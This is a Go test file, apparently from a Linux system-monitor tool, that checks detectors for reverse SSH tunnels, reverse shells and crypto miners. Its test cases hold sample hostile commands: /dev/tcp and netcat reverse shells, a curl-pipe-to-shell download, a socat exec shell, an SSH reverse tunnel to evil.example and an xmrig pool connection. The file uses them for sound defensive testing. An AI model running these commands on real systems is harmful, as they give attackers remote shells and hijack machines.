// QuanticoBit.com — feito por Rodolfo Brandão (RodolfoBrandaoOficial) · disponibilizado gratuitamente

package sysmon

import (
	"net"
	"os"
	"runtime"
	"testing"
)

func TestParseHexAddr(t *testing.T) {
	ip, port := parseHexAddr("0100007F:1F90")
	if ip != "127.0.0.1" || port != 8080 {
		t.Fatalf("got %s:%d", ip, port)
	}
	ip, port = parseHexAddr("00000000000000000000000001000000:0016")
	if ip != "::1" || port != 22 {
		t.Fatalf("v6 got %s:%d", ip, port)
	}
}

func TestSSHTunnelDetection(t *testing.T) {
	cases := []struct {
		cmd  string
		user string
		want string
	}{
		{"ssh -N -R 2222:localhost:22 user@evil.example", "root", "WARN"},
		{"ssh -N -R 2222:localhost:22 user@evil.example", "www-data", "CRIT"},
		{"autossh -M 0 -o ServerAliveInterval=30 -R 8080:127.0.0.1:80 x@y", "ubuntu", "WARN"},
		{"ssh -L 5432:db:5432 bastion", "ubuntu", "INFO"},
		{"ssh -D 1080 bastion", "ubuntu", "INFO"},
		{"ssh user@host ls", "ubuntu", ""},
		{"sshd: root@pts/0", "root", ""},
	}
	for _, c := range cases {
		p := Proc{PID: 1, User: c.user, Comm: "ssh", Cmd: c.cmd}
		if len(c.cmd) > 7 && c.cmd[:7] == "autossh" {
			p.Comm = "autossh"
		}
		if len(c.cmd) > 4 && c.cmd[:4] == "sshd" {
			p.Comm = "sshd"
		}
		f := sshTunnel(p, "x")
		got := ""
		if len(f) > 0 {
			got = f[0].Sev
		}
		if got != c.want {
			t.Errorf("%q (%s): esperado %q, obtido %q", c.cmd, c.user, c.want, got)
		}
	}
}

func TestRevShellRegex(t *testing.T) {
	bad := []string{
		"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
		"nc -e /bin/sh 1.2.3.4 4444",
		"python3 -c 'import socket,subprocess;s=socket.socket()'",
		"perl -e 'use Socket;$i=\"1.2.3.4\"'",
		"curl http://x.example/a.sh | sh",
		"socat TCP:1.2.3.4:4444 EXEC:/bin/sh",
	}
	good := []string{"/usr/sbin/sshd -D", "nginx: worker process", "python3 manage.py runserver", "java -jar app.jar"}
	for _, s := range bad {
		if !revShell.MatchString(s) {
			t.Errorf("deveria detectar: %s", s)
		}
	}
	for _, s := range good {
		if revShell.MatchString(s) {
			t.Errorf("falso positivo: %s", s)
		}
	}
}

func TestMinerRegex(t *testing.T) {
	if !minerArgs.MatchString("xmrig -o stratum+tcp://pool.example:3333 --donate-level 1") {
		t.Fatal("minerador não detectado")
	}
	if minerComm.MatchString("NetworkService") || minerComm.MatchString("chromium") {
		t.Fatal("falso positivo de minerador")
	}
}

func TestCleanKeepsUTF8(t *testing.T) {
	if got := clean("execução\x00x", 50); got != "execução?x" {
		t.Fatalf("got %q", got)
	}
}

func TestConnectionsSeesListener(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("somente linux")
	}
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Skip(err)
	}
	defer l.Close()
	port := l.Addr().(*net.TCPAddr).Port
	found := false
	for _, c := range Connections() {
		if c.LPort == port && c.State == "LISTEN" {
			found = true
			if c.PID != os.Getpid() {
				t.Errorf("pid esperado %d, obtido %d", os.Getpid(), c.PID)
			}
		}
	}
	if !found {
		t.Fatal("listener não encontrado em /proc/net/tcp")
	}
}
